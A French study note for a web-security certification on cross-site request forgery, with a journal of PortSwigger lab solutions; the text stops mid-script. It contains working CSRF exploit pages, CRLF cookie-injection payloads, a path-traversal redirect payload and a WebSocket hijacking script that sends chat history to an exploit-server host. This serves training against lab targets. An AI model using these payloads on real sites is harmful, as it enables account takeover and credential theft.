---
tags: [bscp, client-side, csrf]
niveau: practitioner
statut: à faire
---
# Cross-site request forgery (CSRF)

## En bref
- L'attaque CSRF est une faille web qui permet à un attaquant d'amener un utilisateur à effectuer des actions qu'il n'a pas l'intention de faire. Elle contourne en partie la same-origin policy, censée empêcher des sites différents d'interférer les uns avec les autres.
- Quand l'attaque réussit, la victime exécute une action à son insu: changer son adresse mail, changer son mot de passe, faire un virement bancaire... Selon l'action, l'attaquant peut prendre le contrôle total du compte. Si la victime a un rôle privilégié, il peut prendre le contrôle de toutes les données et fonctionnalités de l'application.

## Types et variantes
### Erreurs courantes dans la validation des jetons CSRF
Les failles CSRF viennent généralement d'une validation défaillante des jetons CSRF. Cette partie du cours passe en revue les erreurs les plus courantes, celles qui permettent à un attaquant de contourner la protection.
**La validation du jeton dépend de la méthode HTTP.** Certaines applications valident correctement le jeton sur une requête POST, mais sautent la validation sur une requête GET. L'attaquant bascule alors en GET pour contourner la protection et mener son attaque :
```http
GET /email/change?email=pwned@evil-user.net HTTP/1.1
Host: vulnerable-website.com
Cookie: session=2yQIDcpia41WrATfjPqvm9tOkDvkMvLm
```
### Contourner les restrictions des cookies SameSite
- SameSite : mécanisme du navigateur qui décide quand les cookies d'un site sont envoyés dans des requêtes venant d'autres sites. Protection partielle contre le CSRF, les cross-site leaks et certaines failles CORS.
- Chrome applique SameSite=Lax par défaut depuis 2021 si le site ne précise rien. Les autres navigateurs devraient suivre.
**Définition du "site" (SameSite)**
- Site = TLD + 1 niveau du nom de domaine (« TLD+1 »). Exemple : `example.com`.
- Le schéma d'URL compte aussi : un lien de `http://app.example.com` vers `https://app.example.com` est considéré comme inter-sites par la plupart des navigateurs.
- eTLD (effective TLD) : prend en compte les suffixes multi-parties traités comme des TLD, par exemple `.co.uk`.
![](Samesite.png)
**Site vs Origine**
- Origine : même schéma + même nom de domaine + même port (le port est souvent déduit du schéma). Plus strict.
- Site : schéma + TLD+1 seulement. Plus large.
- Une requête cross-origin peut être same-site, l'inverse est faux.

| De                        | Vers                           | Même site    | Même origine  |
| ------------------------- | ------------------------------ | ------------ | ------------- |
| `https://example.com`     | `https://example.com`          | Oui          | Oui           |
| `https://app.example.com` | `https://intranet.example.com` | Oui          | Non (domaine) |
| `https://example.com`     | `https://example.com:8080`     | Oui          | Non (port)    |
| `https://example.com`     | `https://example.co.uk`        | Non (eTLD)   | Non (domaine) |
| `https://example.com`     | `http://example.com`           | Non (schéma) | Non (schéma)  |

**Fonctionnement de SameSite**
- Avant SameSite : le navigateur envoyait les cookies à chaque requête vers le domaine émetteur, même déclenchée par un site tiers.
- SameSite permet au navigateur et au propriétaire du site de limiter les requêtes intersites qui incluent un cookie donné. Sans cookie de session, le CSRF échoue.
- Trois niveaux de restriction, pris en charge par tous les navigateurs majeurs : `Strict`, `Lax`, `None`.
- Le développeur fixe le niveau par cookie, via l'attribut `SameSite` dans l'en-tête de réponse `Set-Cookie` :
```http
Set-Cookie: session=0F8tgdOhi9ynR1M9wa3ODa; SameSite=Strict
```
- Aucun niveau ne garantit une immunité totale contre le CSRF
- Sans attribut `SameSite`, Chrome applique `Lax` par défaut : le cookie n'est envoyé en cross-site que sous conditions précises.

**Niveaux de restriction**
***Strict***
- Le cookie n'est envoyé dans aucune requête cross-site : si le site cible n'est pas celui de la barre d'adresse, il est omis.
- Recommandé pour les cookies qui permettent de modifier des données ou d'accéder à des pages réservées aux utilisateurs authentifiés.
- Option la plus sûre, mais dégrade l'expérience utilisateur quand une fonctionnalité cross-site est souhaitée.
***Lax***
- Le cookie est envoyé en cross-site seulement si les deux conditions sont réunis:
	- La requête utilise la méthode GET
	- Elle résulte d'une navigation de haut niveau faite par l'utilisateur (clic sur un lien par exemple)
- Pas de cookie sur les POST cross-site, qui sont les plus exposés au CSRF.
- Pas non plus de cookie sur les requêtes en arrière plan: scripts, iframes, images et autres ressources.
***None***
- `SameSite=None` désactive toutes les restrictions : le cookie est envoyé dans toutes les requêtes vers le site émetteur, y compris celles déclenchées par des sites tiers.
- Comportement par défaut des navigateurs sans attribut `SameSite`, sauf Chrome (qui applique Lax).
- Usage légitime : cookie destiné à un contexte tiers qui ne donne pas accès à des données ou fonctions sensibles (cookies de suivi, par exemple).
- Un cookie en `SameSite=None` ou sans restriction explicite mérite un contrôle : vérifier s'il est vraiment nécessaire. Quand Chrome a introduit Lax par défaut, certains sites ont cassé des fonctionnalités et ont désactivé SameSite sur tous leurs cookies, sensibles compris.
- Un cookie en `SameSite=None` ou sans restriction explicite mérite un contrôle : vérifier s'il est vraiment nécessaire. Quand Chrome a introduit Lax par défaut, certains sites ont cassé des fonctionnalités et ont désactivé SameSite sur tous leurs cookies, sensibles compris.
```http
Set-Cookie: trackingId=0F8tgdOhi9ynR1M9wa3ODa; SameSite=None; Secure
```

**Contourner Lax avec une requête GET**
- Les serveurs ne distinguent pas toujours GET et POST sur un endpoint, même quand ils attendent un formulaire.
- Si le cookie de session est en Lax (explicitement ou par défaut du navigateur), on peut déclencher une requête GET depuis le navigateur de la victime.
- Tant que c'est une navigation de haut niveau, le navigateur envoie le cookie de session.
```html
<script>
document.location = 'https://vulnerable-website.com/account/transfer-payment?recipient=hacker&amount=1000000';
</script>
```
- Si le GET direct est refusé, certains frameworks permettent de surcharger la méthode de la ligne de requête. Symfony, par exemple, accepte un paramètre `_method` qui prévaut sur la méthode réelle pour le routage. D'autres frameworks ont des paramètres équivalents.
```html
<form action="https://vulnerable-website.com/account/transfer-payment" method="GET">
    <input type="hidden" name="_method" value="POST">
    <input type="hidden" name="recipient" value="hacker">
    <input type="hidden" name="amount" value="1000000">
</form>
```

**Contourner Strict avec des gadgets du site**
- Un cookie `SameSite=Strict` n'est inclus dans aucune requête cross-site.
- Contournement possible si on trouve un gadget qui génère une requête secondaire au sein du même site (donc envoyée avec le cookie).
- Gadget typique : une redirection côté client dont la cible est construite dynamiquement à partir d'entrées contrôlables par l'attaquant (paramètres d'URL, par exemple).
- Pour le navigateur, une redirection côté client n'est pas une redirection : la requête qui en résulte est une requête ordinaire, autonome et same-site. Elle inclut donc tous les cookies du site, quelles que soient les restrictions SameSite.
- Si on manipule le gadget pour déclencher une requête secondaire malveillante, on contourne entièrement SameSite.
- Impossible avec une redirection côté serveur : le navigateur sait que la requête suivante découle d'une requête cross-site et applique les restrictions de cookies.

**Contourner SameSite via des domaines frères vulnérables**
- Une requête peut être same-site tout en venant d'une origine différente. Auditer toute la surface d'attaque, domaines frères compris.
- Une faille qui permet de déclencher une requête secondaire arbitraire (XSS, par exemple) sur un domaine frère compromet les défenses de tous les domaines du site.
- Si le site cible utilise des WebSockets, penser au CSWSH (Cross-Site WebSocket Hijacking) : c'est un CSRF qui vise la phase d'établissement de la connexion WebSocket. Voir le cours WebSockets.

 **Contourner les défenses CSRF basées sur le Referer**
 - Certaines applications utilisent l'en-tête `Referer` plutôt qu'un jeton, en vérifiant que la requête vient de leur propre domaine. Moins efficace, souvent contournable.
- `Referer` : en-tête de requête optionnel (mal orthographié dans la spécification HTTP) qui contient l'URL de la page ayant mené à la ressource demandée. Le navigateur l'ajoute automatiquement quand l'utilisateur déclenche une requête (clic sur un lien, envoi d'un formulaire).
- La page source peut le supprimer ou le modifier, souvent pour des raisons de confidentialité.
- Certaines applications valident `Referer` quand il est présent, mais sautent la validation quand il est absent.
- L'attaquant fait supprimer l'en-tête par le navigateur de la victime. Le moyen le plus simple : une balise META dans la page qui héberge l'attaque.
```html
<meta name="referrer" content="never">
```

**Validation naïve contournable**
- Si l'application vérifie que le domaine du `Referer` commence par la valeur attendue, l'attaquant l'utilise comme sous-domaine de son propre domaine :
```
http://vulnerable-website.com.attacker-website.com/csrf-attack
```

- Si elle vérifie seulement que le `Referer` contient son nom de domaine, l'attaquant place la valeur ailleurs dans l'URL :
```
http://attacker-website.com/csrf-attack?vulnerable-website.com
```

- Piège : ça marche souvent dans Burp mais plus dans le navigateur, car de nombreux navigateurs suppriment la query string du `Referer` par défaut.
- Contournement : faire envoyer à la réponse qui contient l'exploit l'en-tête `Referrer-Policy: unsafe-url`, pour que l'URL complète, query string comprise, soit transmise. Attention à l'orthographe : ici `Referrer` prend bien deux r.

## Comment détecter
- 

## Comment exploiter (principe)
- 3 conditions doivent être réunis pour qu'une CSRF soit possible:
1. **Une action pertinente.** L'application contient une action que l'attaquant a intérêt à provoquer. Soit une action privilégiée (modifier les permissions d'autres utilisateurs), soit une action sur les données propres à l'utilisateur (changer son mot de passe).
2. **Une gestion de session basée sur les cookies.** L'action passe par une ou plusieurs requêtes HTTP, et l'application s'appuie uniquement sur les cookies de session pour identifier l'utilisateur. Aucun autre mécanisme ne suit la session ou ne valide les requêtes.
3. **Aucun paramètre imprévisible.** Les requêtes qui déclenchent l'action ne contiennent aucun paramètre dont l'attaquant ne peut pas déterminer ou deviner la valeur. Exemple : une fonction de changement de mot de passe n'est pas vulnérable si l'attaquant doit connaître le mot de passe actuel.
Exemple : une fonction de changement d'adresse e-mail envoie cette requête:
```http
POST /email/change HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 30
Cookie: session=yvthwsztyeQkAPzeQ5gHgTvlyxHfsAfE

email=wiener@normal-user.com
```
Elle remplit les trois conditions :
- Changer l'e-mail intéresse l'attaquant : il peut ensuite déclencher une réinitialisation de mot de passe et prendre le contrôle total du compte.
- Le cookie de session est le seul moyen d'identifier l'utilisateur, il n'y a ni jeton ni autre mécanisme de suivi.
- L'attaquant détermine sans peine les valeurs des paramètres nécessaires.
L'attaquant construit alors une page web avec un formulaire caché qui pointe vers l'action vulnérable. Un script le soumet automatiquement au chargement de la page.
```html
<html>
    <body>
        <form action="https://vulnerable-website.com/email/change" method="POST">
            <input type="hidden" name="email" value="pwned@evil-user.net" />
        </form>
        <script>
            document.forms[0].submit();
        </script>
    </body>
</html>
```
Ainsi quand la victime se rend sur la page de l'attaquant:
1. La page déclenche une requête HTTP vers le site vulnérable.
2. Si la victime est connectée au site, son navigateur ajoute son cookie de session à la requête.
3. Le site traite la requête normalement, la croit émise par la victime et change son adresse e-mail.
Le CSRF est surtout décrit avec une gestion de session par cookies, mais il peut aussi apparaître dès que l'application ajoute automatiquement des identifiants de l'utilisateur aux requêtes, comme avec l'authentification HTTP Basic ou l'authentification par certificat.
### Construire l'exploit avec burp
Écrire le HTML à la main devient pénible quand la requête contient beaucoup de paramètres ou des particularités. Le plus simple est le générateur de CSRF PoC intégré à Burp Suite Professional :
	1. Sélectionner, n'importe où dans Burp, la requête à tester ou à exploiter.
	2. Clic droit, puis Engagement tools / Generate CSRF PoC.
	3. Burp génère le HTML qui déclenche la requête, sans les cookies, que le navigateur de la victime ajoute tout seul.
	4. Ajuster les options du générateur si besoin, notamment pour gérer les requêtes atypiques.
	5. Copier le HTML dans une page web, l'ouvrir dans un navigateur connecté au site vulnérable, et vérifier que la requête part bien et que l'action attendue a lieu.
### Livrer l'exploit à la victime
Le mécanisme de livraison est en gros le même qu'une reflected XSS. L'attaquant héberge le HTML malveillant sur un site qu'il contôle, puis pousse les victimes à le visiter:
- en leur envoyant le lien par e-mail ou par message sur les réseaux sociaux.
- ou, si l'exploit est posé sur un site très fréquenté (un commentaire d'utilisateur, par exemple), en attendant simplement que les gens passent.
Certaines attaques CSRF simples passent par une requête GET et sont entièrement autonomes : une seule URL du site vulnérable suffit. L'attaquant n'a alors pas besoin d'un site externe, il peut proposer directement une URL malveillante sur le domaine vulnérable. Si le changement d'e-mail de l'exemple accepte GET, l'attaque tient en une ligne :
```html
<img src="https://vulnerable-website.com/email/change?email=pwned@evil-user.net">
```

## Pièges et points d'attention BSCP
- 

## Prévention
Aujourd'hui, détecter et exploiter un CSRF oblige souvent à contourner les défenses du site cible du navigateur de la victime ou les deux. Les trois plus courantes sont:
- **Jeton CSRF.** Valeur unique, secrète et imprévisible, générée côté serveur et partagée avec le client. Pour une action sensible (envoi d'un formulaire, par exemple), le client doit renvoyer le bon jeton. L'attaquant a alors beaucoup de mal à fabriquer une requête valide à la place de la victime.
- **Cookies SameSite.** Mécanisme du navigateur qui décide quand les cookies d'un site sont envoyés dans des requêtes venant d'autres sites. Comme les actions sensibles exigent en général un cookie de session authentifié, une bonne restriction SameSite empêche de les déclencher depuis un autre site. Chrome applique SameSite=Lax par défaut depuis 2021. C'est la norme proposée, donc les autres navigateurs majeurs devraient suivre.
- **Validation du Referer.** Certaines applications vérifient l'en-tête HTTP Referer, en général pour s'assurer que la requête vient de leur propre domaine. C'est en règle générale moins efficace que le jeton CSRF.
### Jeton CSRF en détail
Un jeton CSRF est une valeur unique, secrète et imprévisible, générée par l'application côté serveur et partagée avec le client. Pour une action sensible comme l'envoi d'un formulaire, le client doit inclure le bon jeton dans sa requête. Sinon, le serveur refuse d'exécuter l'action.
Le moyen courant de transmettre le jeton au client est un paramètre caché dans le formulaire HTML :
```html
<form name="change-email-form" action="/my-account/change-email" method="POST">
    <label>Email</label>
    <input required type="email" name="email" value="example@normal-website.com">
    <input required type="hidden" name="csrf" value="50FaWgdOhi9M9wyna8taR1k3ODOR8d6u">
    <button class='button' type='submit'> Update email </button>
</form>
```
L'envoi de ce formulaire produit la requête suivante :
```http
POST /my-account/change-email HTTP/1.1
Host: normal-website.com
Content-Length: 70
Content-Type: application/x-www-form-urlencoded

csrf=50FaWgdOhi9M9wyna8taR1k3ODOR8d6u&email=example@normal-website.com
```
Bien implémenté, le jeton rend difficile la construction d'une requête valide au nom de la victime : l'attaquant ne peut pas prédire sa valeur, donc ne peut pas l'inclure dans la requête malveillante.
Le jeton n'est pas forcément envoyé en paramètre caché d'une requête POST. Certaines applications le placent dans un en-tête HTTP, par exemple. Le mode de transmission pèse lourd sur la sécurité de l'ensemble du mécanisme.
#### Erreurs courante dans la validation des jetons CSRF
**La validation du jeton dépend de la méthode HTTP.** Certaines applications valident correctement le jeton sur une requête POST, mais sautent la validation sur une requête GET. L'attaquant bascule alors en GET pour contourner la protection et mener son attaque :
```http
GET /email/change?email=pwned@evil-user.net HTTP/1.1
Host: vulnerable-website.com
Cookie: session=2yQIDcpia41WrATfjPqvm9tOkDvkMvLm
```

**La validation du jeton dépend de sa présence.** Certaines applications valident le jeton quand il est présent, mais sautent la validation quand il est absent. L'attaquant supprime alors le paramètre entier qui contient le jeton, pas seulement sa valeur :
```http
POST /email/change HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 25
Cookie: session=2yQIDcpia41WrATfjPqvm9tOkDvkMvLm

email=pwned@evil-user.net
```

**Le jeton n'est pas lié à la session de l'utilisateur**. Certaines applications ne vérifient pas que le jeton appartient à la même session que l'utilisateur à l'origine de la requête. Elles tiennent un pool de jeton émis et acceptent n'importe quel jeton de ce pool. L’attaquant se connecte avec son propre compte, récupère un jeton valide et le glisse dans l'attaque CSRF contre sa victime.

**Le jeton est lié à un cookie qui n'est pas le cookie de session.** C'est une variante du cas précédent:  l'application lie bien le jeton à un cookie, mais pas celui qui sert à suivre la session de l'utilisateur. Cela arrive facilement quand l'application utilise deux frameworks non intégrés entre eux, l'un pour la gestion de session, l'autre pour la protection CSRF :
```http
POST /email/change HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 68
Cookie: session=pSJYSScWKpmC60LpFOAHKixuFuM4uXWF; csrfKey=rZHCnSzEp8dbI6atzagGoSYyqJqTz5dv

csrf=RhV7yQDO0xcq9gLEah2WVbmuFqyOq7tY&email=wiener@normal-user.com

```
Pour cela, il faut que le site contienne un comportement qui permettra à l'attaquant de déposer un cookie dans le navigateur de sa victime. L'attaque se déroule ainsi:
1. L'attaquant se connecte avec son propre compte et obtient un jeton valide avec son cookie associé.
2. Il exploite le comportement de pose de cookie pour placer son cookie dans le navigateur de la victime.
3. Il fournit son jeton à la victime dans l'attaque CSRF.
Le comportement de pose de cookie n'a pas besoin de se trouver dans la même application que la faille CSRF. Toute autre application du même domaine DNS peut servir, si le cookie contrôlé a une portée (scope) adaptée.

**Le jeton est simplement dupliqué dans un cookie (double submit).** Encore une autre variante: Cette fois-ci l'application ne garde aucune trace côté serveur des jetons émis. Elle duplique chaque jeton respectivement dans un cookie et dans un paramètre de requête, puis vérifie seulement si les 2 valeurs correspondent. Cette méthode, dite « double soumission », est préconisée parce qu'elle est simple à mettre en œuvre et évite tout état côté serveur :
```http
POST /email/change HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 68
Cookie: session=1DQGdzYbOJQzLP7460tfyiv3do7MjyPw; csrf=R8ov2YBfTYmzFyjit8o2hKBuoIjXXVpa

csrf=R8ov2YBfTYmzFyjit8o2hKBuoIjXXVpa&email=wiener@normal-user.com

```
L'attaque redevient possible si le site offre un moyen de poser un cookie dans le navigateur de la victime. Ici, l'attaquant n'a même pas besoin d'un jeton valide. Il lui suffit de :
1. Inventer un jeton, au format attendu si le format est vérifié.
2. Exploiter le comportement de pose de cookie pour placer ce cookie chez la victime.
3. Transmettre le même jeton à la victime dans l'attaque CSRF.
### Lab: SameSite Lax bypass via method override
This lab's change email function is vulnerable to CSRF. To solve the lab, perform a CSRF attack that changes the victim's email address. You should use the provided exploit server to host your attack.
You can log in to your own account using the following credentials: `wiener:peter`

## Labs PortSwigger
- [ ] Apprentice
- [ ] Practitioner
- [ ] Expert

## Journal des labs
### Lab: Vulnérabilité CSRF sans protection
La fonctionnalité de modification de l'adresse e-mail de cet exercice pratique est vulnérable à une attaque CSRF.
Pour résoudre cet exercice, créez un code HTML utilisant une attaque CSRF afin de modifier l'adresse e-mail de l'utilisateur, puis téléchargez-le sur votre serveur d'exploitation.
Vous pouvez vous connecter à votre propre compte à l'aide des identifiants suivants : wiener:peter
#### Solution
1. Open Burp's browser and log in to your account. Submit the "Update email" form, and find the resulting request in your Proxy history.
2. If you're using Burp Suite Professional, right-click on the request and select Engagement tools / Generate CSRF PoC. Enable the option to include an auto-submit script and click "Regenerate".
    Alternatively, if you're using Burp Suite Community Edition, use the following HTML template. You can get the request URL by right-clicking and selecting "Copy URL".
    `<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email"> <input type="hidden" name="email" value="anything@web-security-academy.net"> </form> <script> document.forms[0].submit(); </script>`
3. Go to the exploit server, paste your exploit HTML into the "Body" section, and click "Store".
4. To verify that the exploit works, try it on yourself by clicking "View exploit" and then check the resulting HTTP request and response.
5. Change the email address in your exploit so that it doesn't match your own.
6. Click "Deliver to victim" to solve the lab.

### Lab: CSRF where token validation depends on request method
La fonctionnalité de modification d'adresse e-mail de ce laboratoire est vulnérable aux attaques CSRF. Elle tente de bloquer ces attaques, mais n'applique des mesures de protection qu'à certains types de requêtes.

Pour résoudre cet exercice, utilisez votre serveur d'exploitation pour héberger une page HTML qui utilise une attaque CSRF afin de modifier l'adresse e-mail de l'utilisateur.

Vous pouvez vous connecter à votre propre compte à l'aide des identifiants suivants : wiener:peter
#### Solution
1. Reconnaissance : récupération du formulaire `POST /my-account/change-email` (session wiener + token CSRF).
2. Preuve de la validation en POST : POST avec `csrf=INVALID_TOKEN` → `400 "Invalid CSRF token"`. La protection est bien là.
3. Test du bypass : `GET /my-account/change-email?email=…` sans aucun token → `302 Found`, email changé. La route accepte GET et ne valide rien en GET.
4. Exploitation : exploit HTML déposé sur /exploit :
`<html><body><img src="https://0a6e00f10…academy.net/my-account/change-email?email=pwned@attacker.net"></body></html>`
5. Livraison : `formAction=DELIVER_TO_VICTIM`. Le bot victime (`user-agent Mozilla/5.0 (Victim), IP 10.0.4.234`) a chargé `/exploit`, le navigateur a émis le GET cross-site avec la session admin (cookie `SameSite=None` → envoyé), email changé côté admin.
### Lab: CSRF where token validation depends on token being present
This lab's email change functionality is vulnerable to CSRF.
To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.
You can log in to your own account using the following credentials: `wiener:peter`
#### Solution
1. Login wiener:peter. Changer son email depuis l'UI pour capturer la requête dans Burp Proxy :
2. Dans Repeater, confirmer la vulnérabilité en trois envois :
- Requête originale avec token valide → 302.
   - Token altéré (csrf=AAA) → `400 "Invalid CSRF token".`
   - Paramètre csrf entièrement supprimé du body (et longueur recalculée) → `302, email changé.`
```http
POST /my-account/change-email
Content-Type: application/x-www-form-urlencoded
Cookie: session=<wiener>

email=foo@bar.net&csrf=<token>
```
2. Exploit HTML à déposer sur l'exploit server :
```html
<html>
  <body>
    <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="pwned@attacker.net">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```
3. Exploit server : coller dans **responseBody**, Store, puis Deliver exploit to victim.

### Lab: CSRF where token is not tied to user session
This lab's email change functionality is vulnerable to CSRF. It uses tokens to try to prevent CSRF attacks, but they aren't integrated into the site's session handling system.
To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.
You have two accounts on the application that you can use to help design your attack. The credentials are as follows:
- `wiener:peter`
- `carlos:montoya`
#### Solution
1. Login `wiener:peter`, puis `GET /my-account`. Extraire la valeur du champ csrf dans le formulaire change-email `(ex : T0Y3lt2gbZdkYnCOQl5YDRmgnyOLvqew).`
2. Preuve du bypass (optionnel mais propre) : ouvrir une seconde session navigateur, login `carlos:montoya`, puis dans Repeater `POST /my-account/change-email` avec le cookie de carlos mais le token csrf de wiener. Attendu : `302`, email de carlos modifié.
3. Exploit HTML à déposer sur l'exploit server :
```http
<html>
  <body>
    <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="pwned@attacker.net">
      <input type="hidden" name="csrf" value="<token wiener>">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```
4. Exploit server : coller dans **responseBody**, **Store**, puis **Deliver exploit to victim**. Le bot admin charge la page, le navigateur envoie le POST avec le cookie admin et le token wiener. Serveur valide le token, serveur n'exige pas que le token appartienne à la session admin, email admin modifié.
### Lab: CSRF where token is tied to non-session cookie
This lab's email change functionality is vulnerable to CSRF. It uses tokens to try to prevent CSRF attacks, but they aren't fully integrated into the site's session handling system.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You have two accounts on the application that you can use to help design your attack. The credentials are as follows:

- `wiener:peter`
- `carlos:montoya`

#### Solution
1. Login `wiener:peter`. Observer dans Burp la requête de changement d'email et noter :
   - Le cookie `csrfKey=<K>` (séparé de `session`).
   - La valeur du champ `csrf=<T>` dans le formulaire.
   - `<T>` reste identique tant que `<K>` ne change pas.

2. Confirmer la CRLF injection dans Repeater :
   ```
   GET /?search=foo%0d%0aSet-Cookie:%20csrfKey=INJECTED%3b%20SameSite=None HTTP/1.1
   ```
   Attendu : un `Set-Cookie: csrfKey=INJECTED; SameSite=None; Secure; HttpOnly` dans la réponse.
3. Exploit HTML :
   ```html
   <html>
     <body>
       <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
         <input type="hidden" name="email" value="pwned@attacker.net">
         <input type="hidden" name="csrf" value="<T>">
       </form>
       <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrfKey=<K>%3b%20SameSite=None" onerror="document.forms[0].submit()">
     </body>
   </html>
   ```
   L'ordre importe : le `<img>` déclenche la requête d'injection, `onerror` ne se déclenche qu'après traitement des `Set-Cookie`, puis `submit()` part avec le `csrfKey=<K>` injecté + cookie de session victime + `csrf=<T>` dans le body.
4. Exploit server : `Store`, puis `Deliver exploit to victim`. Suivre `/deliver-to-victim` si le lab tarde à valider.

### Lab: CSRF where token is duplicated in cookie
This lab's email change functionality is vulnerable to CSRF. It attempts to use the insecure "double submit" CSRF prevention technique.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You can log in to your own account using the following credentials: `wiener:peter`

#### Solution
1. Login `wiener:peter`. Observer dans Burp :
   - Un cookie `csrf=<X>` distinct du cookie `session`.
   - Un champ `csrf=<X>` dans le formulaire change-email, de valeur identique au cookie.
1. Dans Repeater, confirmer la vulnérabilité en remplaçant la paire par une valeur arbitraire identique des deux côtés :
   ```
   POST /my-account/change-email
   Cookie: csrf=fake; session=<wiener>

   email=foo@bar.net&csrf=fake
   ```
   Attendu : `302`. Le serveur ne regarde que l'égalité.
2. Confirmer la CRLF injection :
   ```
   GET /?search=foo%0d%0aSet-Cookie:%20csrf=INJECTED%3b%20SameSite=None HTTP/1.1
   ```
   Attendu : un `Set-Cookie: csrf=INJECTED; SameSite=None; Secure; HttpOnly` dans la réponse.
3. Exploit HTML :
   ```html
   <html>
     <body>
       <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
         <input type="hidden" name="email" value="pwned@attacker.net">
         <input type="hidden" name="csrf" value="fake">
       </form>
       <img src="https://<lab-id>.web-security-academy.net/?search=foo%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit()">
     </body>
   </html>
   ```
   La valeur `fake` est arbitraire, elle doit juste être identique dans l'URL d'injection et dans le champ du formulaire. `onerror` garantit que le `Set-Cookie: csrf=fake` est traité par le navigateur avant le `submit()`.
4. Exploit server : `Store`, puis `Deliver exploit to victim`. Suivre `/deliver-to-victim` si le lab tarde à valider.
### Lab: SameSite Lax bypass via method override
This lab's change email function is vulnerable to CSRF. To solve the lab, perform a CSRF attack that changes the victim's email address. You should use the provided exploit server to host your attack.

You can log in to your own account using the following credentials: `wiener:peter`
#### Solution
1. Le cookie session est SameSite=Lax (ou pas d'attribut → Lax par défaut Chrome).
2. POST /my-account/change-email est protégé par un token CSRF valide.
3. L'appli tourne sur un framework (Symfony-like) qui accepte le paramètre _method pour surcharger la méthode HTTP de routage. Un GET ...?_method=POST est routé sur le handler POST, mais côté navigateur reste une requête GET.
4. Lax autorise les cookies sur une navigation top-level en GET → le cookie session part.
5. Sur ce handler "POST virtuel", le token CSRF n'est pas vérifié (c'est la deuxième faille : la validation du token dépend du vrai verbe HTTP, pas du verbe routé). D'où le bypass.
```html
<script>
    document.location = "https://LAB-ID.web-security-academy.net/my-account/change-email?_method=POST&email=pwned@attacker.net";
</script>

```
### Lab: SameSite Strict bypass via client-side redirect
This lab's change email function is vulnerable to CSRF. To solve the lab, perform a CSRF attack that changes the victim's email address. You should use the provided exploit server to host your attack.

You can log in to your own account using the following credentials: `wiener:peter`
#### Solution
1. Login `wiener:peter`. Dans Burp, confirmer que le cookie `session` est bien `SameSite=Strict` dans le Set-Cookie initial. Noter la route cible `POST /my-account/change-email` et le champ caché requis du formulaire : `<input required hidden name='submit' value='1'>`.

2. Preuve que la route accepte un GET avec `submit=1`, en Repeater avec le cookie wiener :

```http
GET /my-account/change-email?email=sanity@foo.net&submit=1
   Cookie: session=<wiener>

```
- Sans submit=1 : 400 "Missing parameter: 'submit'".
- Avec : 302 Location: /my-account?id=wiener, email changé.
     La route traite donc un GET comme un POST tant que submit=1 est présent.
3. Construire la payload de postId :
```http
   postId=1/../../my-account/change-email?email=hacker%40attacker-exploit.net%26submit=1
   - %26 (au lieu de &) empêche que &submit=1 soit interprété comme un deuxième query param de /post/comment/confirmation. Sans ça, searchParams.get("postId") perd submit=1.
   - Après décodage par searchParams.get, la valeur devient 1/../../my-account/change-email?email=hacker@attacker-exploit.net&submit=1.
   - window.location = '/post/' + postId donne /post/1/../../my-account/change-email?email=hacker@attacker-exploit.net&submit=1, que le navigateur normalise en /my-account/change-email?email=hacker@attacker-exploit.net&submit=1
```
    
4. Exploit HTML à déposer sur l'exploit server (responseBody) :
```html
<script>
    document.location = "https://<lab-id>.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=hacker%40attacker-exploit.net%26submit=1";
</script>
```
5. Procédure sur l'exploit server : Store, View exploit pour vérifier que l'email de wiener change (chaîne technique validée), puis Deliver exploit to victim.

### Lab: SameSite Strict bypass via sibling domain
This lab's live chat feature is vulnerable to cross-site WebSocket hijacking (CSWSH). To solve the lab, log in to the victim's account.

To do this, use the provided exploit server to perform a CSWSH attack that exfiltrates the victim's chat history to the default Burp Collaborator server. The chat history contains the login credentials in plain text.

If you haven't done so already, we recommend completing our topic on WebSocket vulnerabilities before attempting this lab.
#### Solution
1. Reconnaissance du lab principal. Visiter `/chat` sans authentification : la page expose un formulaire qui pointe vers `wss://<lab-id>.web-security-academy.net/chat` et charge `/resources/js/chat.js`. À l'ouverture de la WebSocket, le client envoie `READY` et le serveur rejoue l'historique du chat.

2. Trouver le sibling. La réponse à `GET /resources/js/chat.js` porte un header `Access-Control-Allow-Origin: https://cms-<lab-id>.web-security-academy.net`. Ce sibling partage l'eTLD+1 `web-security-academy.net` avec le lab, donc une requête de `cms-<lab-id>...` vers `<lab-id>...` est same-site : Strict envoie le cookie `session` de la victime sur une WebSocket initiée depuis le sibling.

3. XSS reflétée sur le sibling. `GET https://cms-<lab-id>.web-security-academy.net/login?username=X&password=x` renvoie `<p>Invalid username: X</p>` sans échappement. Le serveur accepte GET autant que POST, donc la XSS se déclenche via simple navigation top-level.

4. Script CSWSH à injecter. Ouvrir une WebSocket vers le chat du lab, envoyer `READY`, exfiltrer chaque message reçu vers le logger de l'exploit server (toute requête HTTP vers lui est consignée dans `/log`) :
```js
var ws = new WebSocket("wss://<lab-id>.web-security-academy.net/chat");
ws.onmessage = function(e) {
    fetch("https://<exploit-id>.exploit-server.net/exfil?d=" + encodeURIComponent(e.data));
};
ws.onopen = function() { ws.send("READY"); };
```

5. URL-encoder entièrement `<script>...</script>` et le poser dans le paramètre `username` de l'URL `https://cms-<lab-id>.web-security-academy.net/login?username=<encoded-script>&password=x`.

6. Exploit HTML à déposer sur l'exploit server (`responseBody`) :
```html
<script>
